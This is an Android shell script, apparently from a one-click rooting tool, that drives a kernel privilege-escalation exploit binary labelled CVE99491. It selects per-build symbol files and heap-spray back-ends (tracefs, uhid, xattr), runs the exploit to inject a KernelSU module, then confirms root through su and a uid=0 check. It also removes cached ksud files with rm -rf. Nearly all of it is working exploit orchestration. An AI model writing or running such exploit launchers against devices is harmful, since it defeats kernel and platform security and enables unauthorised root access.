#!/system/bin/sh
# one.sh —— 一键提权：自动取当前管理器自带的 ksud + 内核模块 → exp 装载 → su 收尾。
#
# 相对旧版的关键改动：
#   1) 不再借别的管理器 staging：改名型 ksud（SukiSU Nova 的 librhzssgyojq.so）由 prepko 现扫现取
#   2) 每次运行前清掉跨管理器的陈旧 cache/ksud，避免 exp 用到上一家的
#   3) 收尾不依赖 exp 的 POST（caps-only 下子进程没有 caps，写不了 /data/adb），
#      改为模块进内核后用 su 跑 finish.sh

D=/data/local/tmp/oneroot
MGR=${MGR:-com.sukisu.nova}

loaded() { grep -qE '^(kernelsu|dshtestx) ' /proc/modules 2>/dev/null; }

report_su() {
  INFO=$1
  echo "VERSION=$(echo "$INFO" | sed -n 's/^version: //p' | head -1)"
  echo "UAPI=$(echo "$INFO" | sed -n 's/^uapi_version: //p' | head -1)"
}

echo "MGR=$MGR"

REL=$(uname -r 2>/dev/null)
PROF_REL=$(sed -n 's/.*"release"[[:space:]]*:[[:space:]]*"\([^"]*\)".*/\1/p' "$D/profile.json" 2>/dev/null | head -1)
if [ -n "$PROF_REL" ] && [ "$REL" != "$PROF_REL" ]; then
  echo "RESULT=FAIL"
  echo "ERR=kernel_mismatch"
  echo "running=$REL"
  echo "profile=$PROF_REL"
  exit 0
fi

echo "$MGR" > "$D/mgr" 2>/dev/null

# 已经装好了：直接收尾
if loaded; then
  su -c "sh $D/finish.sh" >/dev/null 2>&1
  if su -c id 2>/dev/null | grep -q 'uid=0'; then
    INFO=$(su -c "/data/adb/ksud debug info" 2>/dev/null)
    echo "RESULT=OK"
    echo "ALREADY=1"
    report_su "$INFO"
  else
    echo "RESULT=OK"
    echo "SU=none"
    echo "NOTE=module_live_no_su"
  fi
  exit 0
fi

B=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)
if [ -f "$D/PARKED" ] && grep -qa "$B" "$D/PARKED" 2>/dev/null; then
  echo "RESULT=NEED_REBOOT"
  exit 0
fi


# 清掉上一家管理器的残留，避免 exp 预装时串味
rm -rf "$D/cache" 2>/dev/null
rm -f /data/local/tmp/ksud /data/local/tmp/cve99491/ksud 2>/dev/null

MGR="$MGR" D="$D" sh "$D/prepko.sh"
KO=$(cat "$D/ko.path" 2>/dev/null)
if [ ! -s "$KO" ]; then
  echo "RESULT=FAIL"
  echo "ERR=no_manager_module"
  exit 0
fi
PROF=$D/profile.$MGR.json
if [ ! -s "$PROF" ]; then
  echo "RESULT=FAIL"
  echo "ERR=no_profile"
  exit 0
fi

SZ=$(wc -c < "$KO" 2>/dev/null | tr -d ' ')
case "$SZ" in
  653664) SYMS=$D/ko-syms-nova.txt ;;
  567312) SYMS=$D/ko-syms-33554.txt ;;
  444552) SYMS=$D/ko-syms-32715.txt ;;
  508792) SYMS=$D/ko-syms-resukisu.txt ;;
  597680) SYMS=$D/ko-syms-fina.txt ;;
  597752) SYMS=$D/ko-syms-fina-33224.txt ;;
  *)      SYMS=$D/ko-syms-kernelsu.txt ;;
esac
[ -f "$SYMS" ] || SYMS=$D/ko-syms-kernelsu.txt
echo "STEP=manager_module sz=$SZ syms=$(basename "$SYMS")"

BUILD_ID=$(getprop ro.build.display.id 2>/dev/null)
case "$BUILD_ID" in
  *17.1.11.1[4-9]*|*17.1.11.[2-9]*) CAPS_DEFAULT=1 ;;
  *) CAPS_DEFAULT=0 ;;
esac
export CVE99491_CAPS_ONLY=${CVE99491_CAPS_ONLY:-$CAPS_DEFAULT}
export CVE99491_CAPS_LOAD=${CVE99491_CAPS_LOAD:-$CAPS_DEFAULT}
if [ "$CVE99491_CAPS_ONLY" = "1" ]; then
  BACK_V=${SPRAY_BACK:-uhid}
else
  BACK_V=${SPRAY_BACK:-xattr}
fi
export CVE99491_SPRAY="$BACK_V"
echo "STEP=caps_only=$CVE99491_CAPS_ONLY build=$BUILD_ID back=$BACK_V"

MODE_V=${MODE:-tracefs}
SPRAY_V=${SPRAY:-256}
SPREAD_V=${SPREAD:-300}
CPU_V=${CPU:-7}

cd "$D" || exit 3
# exp 失败时会留一个持有伪凭证的 holder 进程并继承 stdout；
# 直接把输出重定向到文件，避免 App 的管道永远等不到 EOF 而卡在“提权中”
LOG=/sdcard/Download/DSH-Go/nova-exp.log
: > "$LOG" 2>/dev/null
timeout 180 ./exp --mode="$MODE_V" --profile "$PROF" --workdir "$D" \
      --spread "$SPRAY_V" "$SPREAD_V" --cpu "$CPU_V" \
      --ksu --syms "$SYMS" --ksu-manager "$MGR" > "$LOG" 2>&1 < /dev/null
echo "== exp rc=$? =="
tail -n 40 "$LOG" 2>/dev/null

if loaded; then
  # 模块已进内核：用 su（预装步骤已把管理器自带 ksud 写到 /data/adb）补收尾
  su -c "sh $D/finish.sh" >/dev/null 2>&1
  if su -c id 2>/dev/null | grep -q 'uid=0'; then
    INFO=$(su -c "/data/adb/ksud debug info" 2>/dev/null)
    echo "RESULT=OK"
    report_su "$INFO"
  else
    echo "RESULT=OK"
    echo "SU=none"
    echo "NOTE=module_live_no_su"
  fi
else
  echo "RESULT=FAIL"
fi
